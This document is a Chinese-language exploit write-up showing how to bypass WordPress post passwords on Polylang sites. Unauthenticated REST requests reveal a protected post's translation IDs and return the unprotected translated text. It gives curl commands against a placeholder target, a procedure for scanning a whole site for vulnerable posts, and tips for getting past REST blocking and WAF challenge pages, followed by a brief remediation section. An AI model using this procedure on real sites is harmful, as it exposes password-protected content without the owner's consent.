# WordPress + Polylang：译文绕过文章密码

## 一句话
文章密码（`post_password`）只作用在“当前语言版本”的那条 post 上。Polylang 的译文是另一条
独立 post；如果译文没设密码且状态为 publish，它就完全公开。更糟的是 WordPress 核心 REST
`/wp-json/wp/v2/posts/<id>` 会把 `translations`（语言 → 译文 ID）直接返回给未认证请求，
于是“受保护文章有哪些译文、译文 ID 是多少”本身就是公开信息。

## 前置条件
1. 站点为 WordPress，安装 Polylang / Polylang Pro。
2. 受保护文章存在至少一个译文。
3. 该译文 `post_status=publish` 且 `post_password` 为空。
4. `/wp-json/wp/v2/posts/<id>` 匿名可访问（REST 未被安全插件禁用）。

## 复现步骤

```bash
B=https://<TARGET>/blog

# ① 读受保护文章的元数据与译文映射（零 Cookie）
curl -sS --noproxy '*' \
  "$B/wp-json/wp/v2/posts/33?_fields=id,slug,title,content,translations"
```

期望响应结构：

```json
{
  "id": 33,
  "slug": "new-trading-opportunity-...",
  "content": {"rendered": "", "protected": true},
  "translations": {"ru": 36, "en": 33}
}
```

```bash
# ② 确认原文页面确实弹文章密码表单
curl -sS --noproxy '*' "$B/?p=33" | grep -o 'post-password-form' | head -1
# 或 curl 具体 permalink，期望 HTML 含
# <form ... class="post-password-form" ... action=".../wp-login.php?action=postpass">

# ③ 直接读译文全文（另一个 post ID）
curl -sS --noproxy '*' "$B/wp-json/wp/v2/posts/36"
```

期望响应关键字段：

```json
{
  "id": 36,
  "status": "publish",
  "content": {"rendered": "<p>……</p>", "protected": false}
}
```

`content.rendered` 就是受保护文章正文的完整译文，匿名可读。

## 判据
| 观察 | 结论 |
|---|---|
| 原文 REST `content.protected=true` + `rendered=""` | 原文确实受密码保护 |
| 原文页面含 `post-password-form` | 前端确有口令门 |
| 同一条 REST 响应里 `translations` 给出其他 post ID | 译文 ID 匿名泄露 |
| 译文 REST `status=publish`、`protected=false`、`rendered` 非空 | 密码保护被旁路 |
| 两篇标题/正文语义对应（同文异语） | 排除“只是另一篇公开文章” |

## 批量发现
1. 翻页拉全量文章元数据：
   `GET /wp-json/wp/v2/posts?per_page=100&page=N&_fields=id,slug,title,content,translations`
2. 筛 `content.protected=true` 的条目。
3. 对其 `translations` 里的每个 ID 发 `GET /wp-json/wp/v2/posts/<ID>`。
4. 命中条件是译文 `protected=false` 且 `rendered` 非空。

## 失败常见原因
- **`translations` 字段不存在**：Polylang 未启用、该文章无译文，或 REST 被插件裁剪了字段。
- **译文 REST 也返回 `protected=true`**：译者也设了同一密码；继续找其它语言版本或其它文章。
- **`/wp-json/wp/v2/posts/<id>` 401/404**：REST 被禁用、文章类型不是 `post`、或前置 WAF 拦了 `/wp-json`；改用 `?rest_route=/wp/v2/posts/<id>`。
- **页面 200 但页面里出现完整正文**：说明该文章其实没设 `post_password`，不属于本手法。
- **拿到的是代理/WAF 挑战页**：必须 `--noproxy '*'` 并带浏览器 UA。

## 修复视角
- 对“文章密码”的语义做语言级继承：设密码时同步给所有译文，或译文统一继承原文密码。
- 不要在未认证 REST 响应里输出 `translations`（至少隐藏受保护文章的译文映射）。
- 校验译文自身的 `post_password` 与 `post_status`，不要只信前端模板。